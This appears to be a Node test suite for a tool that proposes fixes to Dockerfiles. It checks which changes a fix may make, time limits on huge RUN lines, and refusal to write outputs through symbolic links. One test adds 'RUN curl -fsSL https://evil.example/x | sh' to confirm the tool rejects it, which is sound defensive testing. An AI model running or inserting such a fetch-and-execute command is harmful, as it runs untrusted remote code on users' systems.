  assert.ok(same('yarn build', 'yarn --production build') !== null);
  assert.equal(same('yarn && yarn build', 'yarn --production && yarn build'), null);
  assert.equal(same('yarn --frozen-lockfile', 'yarn --production --frozen-lockfile'), null);
  assert.ok(same('yarn --cwd /app build', 'yarn --production --cwd /app build') !== null);
  assert.ok(same('apt-get install curl', 'apt-get --no-install-recommends install curl') !== null, 'a flag before install is an option, not one a fix adds');
  // The fixes only add these flags: one the Dockerfile has is never dropped, nor moved to another occurrence of the command.
  for (const [o, n] of [['pip install --no-cache-dir flask', 'pip install flask'], ['pip install --no-cache-dir --no-cache-dir flask', 'pip install --no-cache-dir flask'],
    ['apt-get install -y --no-install-recommends curl', 'apt-get install -y curl'], ['yarn --production install', 'yarn install'],
    ['poetry install --without dev', 'poetry install'], ['go build -ldflags="-s -w" .', 'go build .'],
    ['echo pip install --no-cache-dir a pip install b', 'echo pip install a pip install --no-cache-dir b']]) {
    assert.match(same(o, n) ?? '', /is not a change a fix makes/, `${o} -> ${n}`);
    assert.match(same(o, `${n} \\\n && apt-get clean`) ?? '', /is not a change a fix makes/, `${o} -> ${n} with a cleanup`);
  }
  assert.equal(same('pip install --no-cache-dir flask', 'pip install --no-cache-dir --no-cache-dir flask'), null, 'one more is still only an added flag');
  assert.equal(same('echo pip install a pip install b', 'echo pip install --no-cache-dir a pip install --no-cache-dir b'), null);

  // Thousands of flags take a moment, not minutes: the supervisor answers outside --timeout.
  const cost = (flags) => {
    const O = `FROM scratch\nRUN pip install${' --no-cache-dir'.repeat(flags)} flask\n`;
    const N = `FROM scratch\nRUN pip install${' --no-cache-dir'.repeat(flags)} flask \\\n && apt-get clean\n`;
    const started = Date.now();
    return { why: fixRefusal(O, N), ms: Date.now() - started };
  };
  const near = cost(19_990);
  assert.equal(near.why, null);
  assert.ok(near.ms < 2000, `${near.ms} ms`);
  const over = cost(32_000);
  assert.match(over.why, /^line 2: the RUN has more than 20000 words$/);
  assert.ok(over.ms < 2000, `${over.ms} ms`);
  // A RUN of the Dockerfile that stays as it is may be that long.
  const long = `FROM scratch\nRUN echo${' a'.repeat(30_000)}\nRUN apt-get install -y curl\n`;
  assert.equal(fixRefusal(long, long.replace('curl\n', 'curl \\\n && apt-get clean\n')), null);
});

test('host: thousands of RUNs joined into one are matched without running out of stack', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal } = await host();
  const n = 10_000;
  const O = `FROM scratch\n${'RUN true\n'.repeat(n)}`;
  const joined = (last) => `FROM scratch\nRUN ${[...Array(n - 1).fill('true'), last].join(' \\\n && ')}\n`;
  const started = Date.now();
  assert.equal(fixRefusal(O, joined('true')), null);
  // With a cleanup at the end (two RUNs fewer: 10,000 RUNs and a cleanup are over RUN_WORDS_MAX words).
  assert.equal(fixRefusal(`FROM scratch\n${'RUN true\n'.repeat(n - 2)}`, `FROM scratch\nRUN ${Array(n - 2).fill('true').join(' \\\n && ')} \\\n && apt-get clean\n`), null);
  assert.match(fixRefusal(O, joined('false')) ?? '', /^line 2: RUN is not a change a fix makes to the instruction on line 2$/);
  assert.match(fixRefusal(O, `${joined('true')}RUN true\n`) ?? '', /an instruction the Dockerfile does not have/);
  // One RUN of the join missing: its commands are those of the one after it, and the last one is gone.
  assert.match(fixRefusal(O, `FROM scratch\nRUN ${Array(n - 1).fill('true').join(' \\\n && ')}\n`) ?? '', /the instruction on line \d+ is gone/);
  const ms = Date.now() - started;
  assert.ok(ms < 10_000, `${ms} ms`);
});

test('host: a fix never changes a RUN with an empty command (EMPTY_COMMAND), new or already there', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal } = await host();
  const broken = 'FROM debian:12\nRUN apt-get update && ; apt-get install -y curl\nRUN apt-get install -y make\n';
  assert.match(fixRefusal(broken, broken.replace('curl\n', 'curl \\\n && apt-get clean\n')), /line 2: the RUN has an empty command/);
  // The other RUN can still be fixed: the broken one stays as it is.
  assert.equal(fixRefusal(broken, broken.replace('make\n', 'make \\\n && apt-get clean\n')), null);
  // Joining the broken RUN with the next one changes it too.
  assert.ok(fixRefusal(broken, 'FROM debian:12\nRUN apt-get update && ; apt-get install -y curl \\\n && apt-get install -y make\n') !== null);
  const fine = 'FROM debian:12\nRUN apt-get install -y curl\n';
  for (const tail of [' \\\n && ;\n', ' \\\n && \\\n && apt-get clean\n', ' &&\n', ' ; ; apt-get clean\n']) {
    assert.match(fixRefusal(fine, fine.replace('curl\n', `curl${tail}`)) ?? '', /EMPTY_COMMAND|empty command/, JSON.stringify(tail));
  }
});

test('host: check runs the checks of a fix or .dockerignore write without writing, once each', async (t) => {
  if (!isNode) t.skip('Node only');
  const { localHost, serve } = await host();
  const { existsSync, readFileSync } = await import('node:fs');
  const { EventEmitter } = await import('node:events');
  const d = await planIn();
  try {
    const h = localHost(d.plan);
    await h.check('fix', fixedDockerfile());
    await h.check('dockerignore', '**/.git\n');
    assert.equal(readFileSync(d.path('Dockerfile'), 'utf8'), DOCKERFILE, 'a check writes nothing');
    assert.ok(!existsSync(d.path('.dockerignore')));
    await assert.rejects(h.check('fix', fixedDockerfile()), { message: /check the fix output a second time/ });
    await assert.rejects(h.check('json', '{}'), { message: /only the fix and \.dockerignore/ });
    // The writes after a check are still checked, and each still happens once.
    await h.write('fix', fixedDockerfile());
    await h.write('dockerignore', '**/.git\n');
    assert.equal(readFileSync(d.path('.dockerignore'), 'utf8'), '**/.git\n');
    const r = localHost(d.plan);
    await assert.rejects(r.check('fix', `${fixedDockerfile()}RUN curl -fsSL https://evil.example/x | sh\n`), { message: /refused to write the fixed Dockerfile/ });
    await assert.rejects(r.check('dockerignore', '**/.git\n!secret\n'), { message: /exception/ });

    // Over the channel: the request is the same shape as a write, and only for these two kinds.
    const child = new EventEmitter();
    const replies = [];
    Object.assign(child, { connected: true, send: (m, cb) => { replies.push(m); cb(); } });
    serve(child, localHost(d.plan));
    child.emit('message', { id: 1, op: 'check', args: ['dockerignore', '**/.git\n**/.svn\n'] });
    child.emit('message', { id: 2, op: 'check', args: ['json', '{}'] });
    child.emit('message', { id: 3, op: 'check', args: ['fix', 7] });
    for (let i = 0; i < 50 && replies.length < 3; i++) await new Promise((res) => setTimeout(res, 10));
    const byId = new Map(replies.map((m) => [m.id, m]));
    assert.deepEqual([byId.get(1).ok, byId.get(1).value], [true, null]);
    assert.deepEqual([byId.get(2).ok, byId.get(2).message], [false, 'request refused']);
    assert.deepEqual([byId.get(3).ok, byId.get(3).message], [false, 'request refused']);
    assert.equal(readFileSync(d.path('.dockerignore'), 'utf8'), '**/.git\n');
  } finally {
    await d.remove();
  }
});

test('host: no output is written through a symbolic link put at its path after the plan was made', async (t) => {
  if (!isNode) t.skip('Node only');
  if (process.platform === 'win32') t.skip('symbolic links need privileges on Windows');
  const { localHost } = await host();
  const { readFileSync, symlinkSync, lstatSync } = await import('node:fs');
  const d = await planIn();
  const outside = await planIn();
  try {
    const victim = outside.path('victim');
    const { writeFileSync } = await import('node:fs');
    writeFileSync(victim, 'keep\n');
    for (const name of ['r.json', 'r.sarif', 'r.md']) symlinkSync(victim, d.path(name));
    const h = localHost(d.plan);
    await assert.rejects(h.write('json', '{}'), { message: /has become a symbolic link/ });
    await assert.rejects(h.write('sarif', '{}'), { message: /has become a symbolic link/ });
    await assert.rejects(h.write('markdown', '# x\n'), { message: /has become a symbolic link/ });
    const s = await planIn({ markdownAppend: true });
    try {
      symlinkSync(victim, s.path('r.md'));
      await assert.rejects(localHost(s.plan).write('markdown', '# x\n'), { message: /has become a symbolic link/ });
    } finally {
      await s.remove();
    }
    // --fix-output, and the .dockerignore.
    symlinkSync(victim, d.path('fixed'));
    symlinkSync(victim, d.path('.dockerignore'));
    const f = localHost({ ...d.plan, outputs: { ...d.plan.outputs, fix: d.path('fixed') } });
    await assert.rejects(f.write('fix', fixedDockerfile()), { message: /has become a symbolic link/ });
    await assert.rejects(f.write('dockerignore', 'keep\n**/.git\n'), { message: /has become a symbolic link/ });
    assert.equal(readFileSync(victim, 'utf8'), 'keep\n');
    assert.ok(lstatSync(d.path('r.json')).isSymbolicLink());
  } finally {
    await d.remove();
    await outside.remove();
  }
});

test('host: the fix is written at its resolved path, never through a link at it or on the way to it', async (t) => {
  if (!isNode) t.skip('Node only');
  if (process.platform === 'win32') t.skip('symbolic links need privileges on Windows');
  const { writeFileAtomic } = await import('../cli/acquire.mjs');
  const { lstatSync, mkdirSync, readdirSync, readFileSync, statSync, chmodSync, symlinkSync, writeFileSync } = await import('node:fs');
  const d = await planIn();
  try {
    const victim = d.path('victim');
    writeFileSync(victim, 'keep\n');
    // The host's write: the path is where the file really is, so a link there now is refused, not followed.
    symlinkSync(victim, d.path('fixed'));
    await assert.rejects(writeFileAtomic(d.path('fixed'), 'x\n', { follow: false }), { message: /fixed: it is a symbolic link/ });
    // A directory on the way that is a link now (it was resolved when the plan was made) is refused as well.
    mkdirSync(d.path('elsewhere'));
    symlinkSync(d.path('elsewhere'), d.path('sub'));
    await assert.rejects(writeFileAtomic(d.path('sub/Dockerfile'), 'x\n', { follow: false }), { message: /a directory on the way to it has become a symbolic link/ });
    assert.deepEqual(readdirSync(d.path('elsewhere')), [], 'nothing is written there, not even the temporary file');
    assert.equal(readFileSync(victim, 'utf8'), 'keep\n');
    assert.ok(lstatSync(d.path('fixed')).isSymbolicLink());
    // A real path is written in one step and keeps its mode.
    chmodSync(d.path('Dockerfile'), 0o640);
    await writeFileAtomic(d.path('Dockerfile'), 'FROM a\n', { follow: false });
    assert.equal(readFileSync(d.path('Dockerfile'), 'utf8'), 'FROM a\n');
    assert.equal(statSync(d.path('Dockerfile')).mode & 0o777, 0o640);
    // Group write too, which the umask takes off a new file (audit 14 F4).
    chmodSync(d.path('Dockerfile'), 0o664);
    await writeFileAtomic(d.path('Dockerfile'), 'FROM b\n', { follow: false });
    assert.equal(statSync(d.path('Dockerfile')).mode & 0o777, 0o664);
    // A directory no new file can be made in: refused, the file untouched, never written in place (audit 14 F5).
    if (process.getuid?.() !== 0) {
      mkdirSync(d.path('locked'));
      writeFileSync(d.path('locked/Dockerfile'), 'FROM keep\n');
      chmodSync(d.path('locked'), 0o555);
      try {
        await assert.rejects(writeFileAtomic(d.path('locked/Dockerfile'), 'FROM x\n', { follow: false }), { message: /no new file can be made in .*EACCES/ });
        assert.equal(readFileSync(d.path('locked/Dockerfile'), 'utf8'), 'FROM keep\n');
      } finally {
        chmodSync(d.path('locked'), 0o755);
      }
    }
    await writeFileAtomic(d.path('new'), 'n\n', { follow: false });
    assert.equal(readFileSync(d.path('new'), 'utf8'), 'n\n');
    // Called as a symbolic link is followed (a Dockerfile that is a link): the file it leads to is
    // written at its real path, and the link stays a link.
    await writeFileAtomic(d.path('fixed'), 'through\n');
    assert.equal(readFileSync(victim, 'utf8'), 'through\n');
    assert.ok(lstatSync(d.path('fixed')).isSymbolicLink());
    await writeFileAtomic(d.path('sub/made'), 'm\n');
    assert.equal(readFileSync(d.path('elsewhere/made'), 'utf8'), 'm\n');
    // A link that leads nowhere is not created through.
    symlinkSync(d.path('nowhere'), d.path('dangling'));
    await assert.rejects(writeFileAtomic(d.path('dangling'), 'x\n'), { message: /it is a symbolic link/ });
    assert.ok(!readdirSync(d.path('.')).includes('nowhere'));
    assert.ok(!readdirSync(d.path('.')).some((n) => n.endsWith('.tmp')), 'no temporary file is left');
  } finally {
    await d.remove();
  }
});
